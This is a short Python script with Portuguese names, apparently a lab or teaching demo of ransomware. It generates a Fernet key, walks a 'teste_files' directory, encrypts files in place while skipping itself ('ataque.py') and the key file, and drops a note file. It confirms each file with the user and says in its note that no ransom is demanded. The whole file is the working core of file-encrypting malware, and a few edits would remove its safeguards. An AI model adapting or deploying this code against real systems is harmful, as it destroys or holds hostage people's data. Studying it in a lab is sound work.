import os
from cryptography.fernet import Fernet
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)


def carregar_chave():
    return open("chave.key", "rb").read()


def criptografia_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo,"rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo,"wb") as file:
        file.write(dados_encriptados)


def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ataque.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista


def mensagem_informativa():
    with open("leia_nosso_arquivo.txt", "w") as f:
        f.write("Operação concluída em modo de teste.\n")
        f.write("Este arquivo é apenas informativo — sem pedido de resgate.\n")

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("teste_files")
    for arquivo in arquivos:
     resp = input(f"Criptografar '{arquivo}'? (s/N): ").strip().lower()
     if resp == "s":
      criptografia_arquivo(arquivo, chave)
    mensagem_informativa()
    print("Processamento concluído (apenas arquivos confirmados).")

if __name__ == "__main__":
    main()